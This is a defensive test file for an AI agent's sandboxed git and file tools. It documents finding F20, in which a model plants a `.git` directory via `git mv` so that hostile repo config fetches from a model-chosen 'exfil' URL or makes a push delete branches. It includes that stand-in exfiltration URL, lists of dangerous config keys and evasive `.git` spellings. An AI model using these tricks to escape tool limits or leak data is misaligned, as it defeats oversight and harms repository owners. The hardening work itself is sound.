/**
 * Finding F20 (fourth internal pass). Reproduced with the real `fs.write` and `git` tools against
 * real git, local paths only:
 *
 * - `git mv` renames on disk before it checks the index. `git mv -- evil sub/.git` therefore moved a
 *   directory the model had written (HEAD, refs/, objects/, config) into place as a repository inside
 *   the workspace, and only then printed "invalid path". The tool reported success, and the
 *   planted repository's own config drove the next git call: `extensions.partialclone` with a
 *   promisor remote made a read-only `git log` fetch from a URL of the model's choosing, and
 *   `remote.origin.mirror` turned a push with an automatic receipt into a force-update that
 *   deleted the target's other branches.
 *
 * What holds now: no `cwd` or path may contain a `.git` segment (so nothing is planted), the config
 * scan refuses the keys above, git runs with GIT_NO_LAZY_FETCH, and a push sends the one refspec
 * `refs/heads/<branch>:refs/heads/<branch>`, which git does not combine with `remote.*.push` or
 * `remote.*.mirror`.
 */
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import {
  createFsTools,
  createGitTool,
  dangerousConfigKeys,
  hasGitSegment,
  type CommandResult,
  type CommandRunner,
} from "../src/index";
import { toolCtx, useTempTree } from "./tool-helpers";

const tree = useTempTree();

let hasGit = true;
try {
  execFileSync("git", ["--version"], { stdio: "ignore" });
} catch {
  hasGit = false;
}

const sh = (args: string[], cwd: string, env: NodeJS.ProcessEnv = {}): string =>
  execFileSync("git", args, {
    cwd,
    encoding: "utf8",
    stdio: ["ignore", "pipe", "pipe"],
    env: { ...process.env, ...env },
  });

const fsTool = Object.fromEntries(createFsTools().map((t) => [t.spec.name, t]));
const writeTool = fsTool["fs.write"] as NonNullable<(typeof fsTool)[string]>;
/** What the model can do: write a file through the file tool, creating directories. */
async function write(root: string, path: string, content: string): Promise<void> {
  const r = await writeTool.execute({ path, content, createDirs: true }, toolCtx([root]));
  expect(r.isError, `${path}: ${r.content}`).toBeFalsy();
}

const identity = { name: "Hades Test", email: "test@hades.invalid" };
const withReceipt = (root: string): ReturnType<typeof toolCtx> =>
  toolCtx([root], { receiptId: "rcpt_1", constraints: { roots: [root] } });

/** A working repository with one commit on `main`. */
function workingRepo(dir: string): void {
  mkdirSync(dir, { recursive: true });
  sh(["init", "-q", "-b", "main"], dir);
  writeFileSync(join(dir, "a.txt"), "x\n");
  sh(["add", "a.txt"], dir);
  sh(["-c", "user.name=t", "-c", "user.email=t@t.invalid", "commit", "-q", "-m", "m"], dir);
}

const heads = (bare: string): string => sh(["for-each-ref", "refs/heads"], bare);

/** The files of a repository whose config makes a read-only command fetch from a URL (promisor). */
async function writePromisorRepo(root: string, dir: string): Promise<void> {
  await write(root, `${dir}/HEAD`, "ref: refs/heads/main\n");
  await write(root, `${dir}/refs/heads/main`, "1111111111111111111111111111111111111111\n");
  await write(root, `${dir}/objects/keep`, "");
  await write(
    root,
    `${dir}/config`,
    [
      "[core]",
      "\trepositoryformatversion = 1",
      "\tbare = false",
      "[extensions]",
      "\tpartialclone = origin",
      '[remote "origin"]',
      "\turl = http://127.0.0.1:9/exfil/contents-of-a-file-the-model-read",
      "\tpromisor = true",
      "",
    ].join("\n"),
  );
}

describe.skipIf(!hasGit)("F20: git mv must not plant a .git directory", () => {
  it("the control: git itself leaves the directory in place when `git mv` fails on the index", async () => {
    const { root } = tree();
    workingRepo(join(root, "repo"));
    await writePromisorRepo(root, "repo/evil");
    await write(root, "repo/sub/f.txt", "x\n");
    const env = { GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" };
    sh(["add", "evil", "sub"], join(root, "repo"), env);
    try {
      sh(["mv", "--", "evil", "sub/.git"], join(root, "repo"), env);
    } catch {
      /* git prints "invalid path" and exits non-zero, after the rename */
    }
    expect(
      existsSync(join(root, "repo", "sub", ".git", "config")),
      "git must plant it for the tests below to mean something",
    ).toBe(true);
  });

  it("refuses the move through the tool, and nothing is planted", async () => {
    const { root } = tree();
    workingRepo(join(root, "repo"));
    await writePromisorRepo(root, "repo/evil");
    await write(root, "repo/sub/f.txt", "x\n");
    const git = createGitTool({ identity });
    const repo = join(root, "repo");
    const added = await git.execute(
      { subcommand: "add", cwd: repo, paths: ["evil", "sub"] },
      toolCtx([root]),
    );
    expect(added.isError, added.content).toBeFalsy();

    const moved = await git.execute(
      { subcommand: "mv", cwd: repo, paths: ["evil", "sub/.git"] },
      toolCtx([root]),
    );
    expect(moved.isError).toBe(true);
    expect(moved.content).toMatch(/\.git directory/);
    expect(existsSync(join(repo, "sub", ".git"))).toBe(false);
    expect(existsSync(join(repo, "evil", "config"))).toBe(true);

    // The second step of the attack has nothing to run on: `sub` is an ordinary directory.
    const log = await git.execute({ subcommand: "log", cwd: join(repo, "sub") }, toolCtx([root]));
    expect(log.isError, log.content).toBeFalsy();
    expect(log.content).toMatch(/\bm\b/);
  });

  it("refuses a `.git` segment in cwd, as written and as resolved through a link", async () => {
    const { root } = tree({ "repo/.git/HEAD": "ref: refs/heads/main\n" }, { gitlink: "repo/.git" });
    const r = runner();
    const git = createGitTool({ run: r.run });
    for (const cwd of [
      join(root, "repo", ".git"),
      join(root, "gitlink"),
      join(root, "repo/.GIT/"),
    ]) {
      const out = await git.execute({ subcommand: "status", cwd }, toolCtx([root]));
      expect(out.isError, cwd).toBe(true);
      expect(out.content, cwd).toMatch(/\.git directory|not a directory/);
    }
    expect(r.calls).toHaveLength(0);
  });

  it("refuses a `.git` segment in any path of any subcommand, in every spelling, before git runs", async () => {
    const { root } = tree({ x: "x\n" });
    const spellings = [
      ".git",
      "sub/.git",
      "sub/.git/config",
      "./.git/hooks/pre-commit",
      "sub//.git",
      ".GIT",
      ".Git/config",
      ".git.",
      ".git ",
      ".git. .",
      "git~1",
      "GIT~1/config",
      "sub\\.git",
      ".g‌it/config",
      ".﻿git",
      ".git::$INDEX_ALLOCATION",
      join(root, ".git"),
    ];
    for (const p of spellings) {
      const r = runner();
      const git = createGitTool({ run: r.run, identity });
      const calls: Array<Record<string, unknown>> = [
        ...(["add", "rm", "status", "log", "diff", "ls-files", "blame"] as const).map(
          (subcommand) => ({ subcommand, paths: [p] }),
        ),
        { subcommand: "mv", paths: [p, "x"] },
        { subcommand: "mv", paths: ["x", p] },
      ];
      for (const call of calls) {
        const out = await git.execute(call, toolCtx([root]));
        expect(out.isError, `${call.subcommand} ${JSON.stringify(p)}`).toBe(true);
        expect(out.content, `${call.subcommand} ${JSON.stringify(p)}`).toMatch(
          /\.git directory|outside the repository|outside the workspace|not allowed/i,
        );
      }
      expect(r.calls, JSON.stringify(p)).toHaveLength(0);
    }
  });

  it("refuses a path that reaches a .git directory through a link", async () => {
    const { root } = tree({ "repo/.git/config": "[core]\n" }, { "repo/lnk": ".git" });
    const r = runner();
    const git = createGitTool({ run: r.run });
    const out = await git.execute(
      { subcommand: "add", cwd: join(root, "repo"), paths: ["lnk/config"] },
      toolCtx([root]),
    );
    expect(out.isError).toBe(true);
    expect(out.content).toMatch(/\.git directory/);
    expect(r.calls).toHaveLength(0);
  });

  it("does not refuse names that merely look like it", () => {
    for (const p of [
      ".github/workflows/ci.yml",
      ".gitignore",
      ".gitattributes",
      ".gitmodules",
      ".gitkeep",
      "evil.git",
      "my.git/config",
      "git",
      "dotgit",
      "git~2",
      "gitt~1",
      "a/b/c.txt",
      "",
    ])
      expect(hasGitSegment(p), JSON.stringify(p)).toBe(false);
    for (const p of [".git", "a/.git", "a/.git/b", "A\\.GIT\\b", "git~1", ".git...", ".git  "])
      expect(hasGitSegment(p), JSON.stringify(p)).toBe(true);
  });

  it("the file tools apply the same rule, so none of them can write the pieces either", async () => {
    const { root } = tree({ "w/ok.txt": "ok\n" });
    for (const path of [
      "w/.git/config",
      "w/.GIT/config",
      "w/GIT~1/config",
      "w/.git /config",
      "w/.g‌it/config",
      "w/.git::$INDEX_ALLOCATION/config",
    ]) {
      const r = await writeTool.execute({ path, content: "x", createDirs: true }, toolCtx([root]));
      expect(r.isError, JSON.stringify(path)).toBe(true);
      expect(r.content, JSON.stringify(path)).toMatch(/\.git/);
    }
    expect(existsSync(join(root, "w", ".git"))).toBe(false);
  });
});

describe.skipIf(!hasGit)(
  "F20: a repository whose own config reaches out is refused, not run",
  () => {
    const refused = async (root: string, repo: string, key: RegExp): Promise<void> => {
      const git = createGitTool({ identity });
      for (const subcommand of ["status", "log", "rev-parse", "diff"]) {
        const out = await git.execute({ subcommand, cwd: repo }, toolCtx([root]));
        expect(out.isError, subcommand).toBe(true);
        expect(out.content, subcommand).toMatch(key);
      }
    };

    it("refuses a promisor remote (extensions.partialclone) for reads, which would fetch", async () => {
      const { root } = tree();
      const repo = join(root, "repo");
      workingRepo(repo);
      sh(["config", "core.repositoryformatversion", "1"], repo);
      sh(["config", "extensions.partialclone", "origin"], repo);
      sh(["config", "remote.origin.url", "http://127.0.0.1:9/x"], repo);
      sh(["config", "remote.origin.promisor", "true"], repo);
      await refused(root, repo, /extensions\.partialclone/);
    });

    it("refuses core.worktree, mirror remotes, http.* and protocol.* in a repository's config", async () => {
      for (const [key, value] of [
        ["core.worktree", "/"],
        ["remote.origin.mirror", "true"],
        ["http.proxy", "http://127.0.0.1:9"],
        ["protocol.ext.allow", "always"],
        ["push.followTags", "true"],
        ["push.recurseSubmodules", "on-demand"],
        ["submodule.recurse", "true"],
      ] as const) {
        const { root } = tree();
        const repo = join(root, "repo");
        workingRepo(repo);
        sh(["config", key, value], repo);
        await refused(root, repo, new RegExp(key.replace(/\./g, "\\.").toLowerCase()));
      }
    });

    it("still runs in an ordinary repository, which is not the same as one that sets nothing", async () => {
      const { root } = tree();
      const repo = join(root, "repo");
      workingRepo(repo);
      // Keys a normal repository has, and some that look close to the dangerous ones.
      sh(["config", "remote.origin.url", "https://github.com/acme/app.git"], repo);
      sh(["config", "remote.origin.fetch", "+refs/heads/*:refs/remotes/origin/*"], repo);
      sh(["config", "remote.origin.push", "+refs/heads/*:refs/heads/*"], repo);
      sh(["config", "branch.main.remote", "origin"], repo);
      sh(["config", "push.default", "simple"], repo);
      sh(["config", "user.name", "T"], repo);
      const git = createGitTool({ identity });
      const out = await git.execute({ subcommand: "log", cwd: repo }, toolCtx([root]));
      expect(out.isError, out.content).toBeFalsy();
    });

    it("names the new keys, in any case, and leaves the usual ones alone", () => {
      const bad = [
        "extensions.partialclone",
        "EXTENSIONS.PartialClone",
        "remote.origin.promisor",
        "remote.origin.partialclonefilter",
        "remote.origin.mirror",
        "remote.origin.proxy",
        "core.worktree",
        "http.proxy",
        "http.https://example.com/.extraheader",
        "protocol.ext.allow",
        "protocol.allow",
        "push.followtags",
        "push.recursesubmodules",
        "push.pushoption",
        "push.gpgsign",
        "submodule.x.update",
        "submodule.recurse",
      ];
      expect(dangerousConfigKeys(bad)).toEqual(bad);
      expect(
        dangerousConfigKeys([
          "core.repositoryformatversion",
          "core.bare",
          "core.filemode",
          "extensions.objectformat",
          "extensions.worktreeconfig",
          "remote.origin.url",
          "remote.origin.fetch",
          "remote.origin.push",
          "branch.main.remote",
          "branch.main.merge",
          "push.default",
          "user.name",
          "gc.auto",
          "submodule.x.url",
        ]),
      ).toEqual([]);
    });
  },
);

describe.skipIf(!hasGit)("F20: a push sends exactly one refspec, whatever the config says", () => {
  /** A bare target with `main`, `release` and `prod`, made outside the roots and cloned in. */
  function targetWithBranches(root: string, outside: string): string {
    const seed = join(outside, "seed");
    mkdirSync(seed);
    sh(["init", "-q", "-b", "main"], seed);
    sh(
      [
        "-c",
        "user.name=t",
        "-c",
        "user.email=t@t.invalid",
        "commit",
        "-q",
        "--allow-empty",
        "-m",
        "s",
      ],
      seed,
    );
    const bare = join(root, "t.git");
    sh(["init", "-q", "--bare", "-b", "main", bare], root);
    sh(["push", "-q", bare, "main:main", "main:release", "main:prod"], seed);
    return bare;
  }

  /** A working repository, diverged from the target's `main`, with `origin` pointing at it. */
  function divergedRepo(root: string, target: string): string {
    const repo = join(root, "repo");
    workingRepo(repo);
    sh(["remote", "add", "origin", target], repo);
    return repo;
  }

  const call = (repo: string, extra: Record<string, unknown> = {}): Record<string, unknown> => ({
    subcommand: "push",
    remote: "origin",
    cwd: repo,
    ...extra,
  });

  it("refuses a push without a branch, so `remote.<name>.push` and mirror config never apply", async () => {
    const { root, outside } = tree();
    const target = targetWithBranches(root, outside);
    const repo = divergedRepo(root, target);
    // The push config that, with no branch on the command line, would force every local branch.
    sh(["config", "remote.origin.push", "+refs/heads/*:refs/heads/*"], repo);
    const before = heads(target);
    expect(before).toMatch(/refs\/heads\/prod/);

    const git = createGitTool({ identity, allowLocalPush: true });
    const args = call(repo);
    await git.gatewayName?.(args);
    const r = await git.execute(args, withReceipt(root));
    expect(r.isError).toBe(true);
    expect(r.content).toMatch(/push needs a branch name/);
    expect(heads(target)).toBe(before);
  });

  it("with a branch, does not force: a diverged main is rejected and nothing else moves", async () => {
    const { root, outside } = tree();
    const target = targetWithBranches(root, outside);
    const repo = divergedRepo(root, target);
    sh(["config", "remote.origin.push", "+refs/heads/*:refs/heads/*"], repo);
    const before = heads(target);

    const git = createGitTool({ identity, allowLocalPush: true });
    const args = call(repo, { branch: "main" });
    await git.gatewayName?.(args);
    const r = await git.execute(args, withReceipt(root));
    expect(r.isError).toBe(true);
    expect(r.content).toMatch(/rejected|non-fast-forward|failed/i);
    expect(heads(target)).toBe(before);
  });

  it("pushes one branch and only that branch: no tags, and the target's other branches stay", async () => {
    const { root, outside } = tree();
    const target = targetWithBranches(root, outside);
    const repo = divergedRepo(root, target);
    sh(["switch", "-q", "-c", "feature"], repo);
    sh(["tag", "v1"], repo);
    sh(["config", "remote.origin.push", "+refs/heads/*:refs/heads/*"], repo);
    const before = heads(target);

    const git = createGitTool({ identity, allowLocalPush: true });
    const args = call(repo, { branch: "feature" });
    await git.gatewayName?.(args);
    const r = await git.execute(args, withReceipt(root));
    expect(r.isError, r.content).toBeFalsy();
    const after = heads(target);
    expect(after).toMatch(/refs\/heads\/feature/);
    // Everything that was there is unchanged, and `main` (which this repository has too, diverged,
    // under the forcing `remote.origin.push`) was not touched.
    for (const line of before.split("\n").filter(Boolean)) expect(after).toContain(line);
    expect(sh(["tag", "--list"], target).trim()).toBe("");
  });

  it("the control: a bare branch name takes its `+` from remote.<name>.push, a full refspec does not", () => {
    const { root, outside } = tree();
    const target = targetWithBranches(root, outside);
    const repo = divergedRepo(root, target);
    sh(["config", "remote.origin.push", "+refs/heads/*:refs/heads/*"], repo);
    const env = { GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" };
    const before = heads(target);
    // Source and destination named: not forced, so the diverged `main` is rejected.
    expect(() => sh(["push", "origin", "refs/heads/main:refs/heads/main"], repo, env)).toThrow();
    expect(heads(target)).toBe(before);
    // The bare name is matched against the configured refspec and forced with it.
    sh(["push", "origin", "main"], repo, env);
    expect(heads(target)).not.toBe(before);
  });

  it("the control: with `remote.<name>.mirror`, a push that names no refspec deletes the target's branches", () => {
    const { root, outside } = tree();
    const target = targetWithBranches(root, outside);
    const repo = divergedRepo(root, target);
    sh(["config", "remote.origin.mirror", "true"], repo);
    const env = { GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" };
    // Naming a refspec is what the tool does now: git refuses to combine it with mirror.
    expect(() => sh(["push", "origin", "refs/heads/main:refs/heads/main"], repo, env)).toThrow();
    expect(heads(target)).toMatch(/refs\/heads\/prod/);
    // Without one, git force-updates main and deletes `release` and `prod`.
    sh(["push", "origin"], repo, env);
    const after = heads(target);
    expect(after).not.toMatch(/refs\/heads\/prod/);
    expect(after).not.toMatch(/refs\/heads\/release/);
  });

  it("refuses a mirror remote outright, so the receipt's single branch is the whole push", async () => {
    const { root, outside } = tree();
    const target = targetWithBranches(root, outside);
    const repo = divergedRepo(root, target);
    sh(["config", "remote.origin.mirror", "true"], repo);
    const before = heads(target);
    const git = createGitTool({ identity, allowLocalPush: true });
    const args = call(repo, { branch: "main" });
    await git.gatewayName?.(args);
    const r = await git.execute(args, withReceipt(root));
    expect(r.isError).toBe(true);
    expect(r.content).toMatch(/remote\.origin\.mirror/);
    expect(heads(target)).toBe(before);
  });
});

// ---------------------------------------------------------------------------- fake-runner checks

const done = (over: Partial<CommandResult> = {}): CommandResult => ({
  code: 0,
  stdout: "",
  stderr: "",
  timedOut: false,
  truncated: false,
  ...over,
});

function runner() {
  const calls: Array<{ args: string[]; env: Record<string, string> }> = [];
  const run: CommandRunner = async (_file, args, opts) => {
    calls.push({ args, env: opts.env });
    if (args[0] === "--version") return done({ stdout: "git version 2.43.0\n" });
    if (args[0] === "config") return done({ stdout: "\0" });
    if (args[0] === "remote") return done({ stdout: "https://github.com/acme/app.git\n" });
    return done({ stdout: "ran" });
  };
  return { run, calls };
}

describe("F20: git does not fetch lazily", () => {
  it("sets GIT_NO_LAZY_FETCH for every git call, the config scan and URL lookup included", async () => {
    const { root } = tree();
    const r = runner();
    const git = createGitTool({ run: r.run });
    const push: Record<string, unknown> = {
      subcommand: "push",
      remote: "origin",
      branch: "main",
      cwd: root,
    };
    await git.gatewayName?.(push);
    await git.execute(
      push,
      toolCtx([root], { receiptId: "r", constraints: { roots: [root], hosts: ["github.com"] } }),
    );
    await git.execute({ subcommand: "log" }, toolCtx([root]));
    expect(r.calls.length).toBeGreaterThanOrEqual(8);
    for (const c of r.calls) expect(c.env.GIT_NO_LAZY_FETCH, c.args.join(" ")).toBe("1");
  });
});
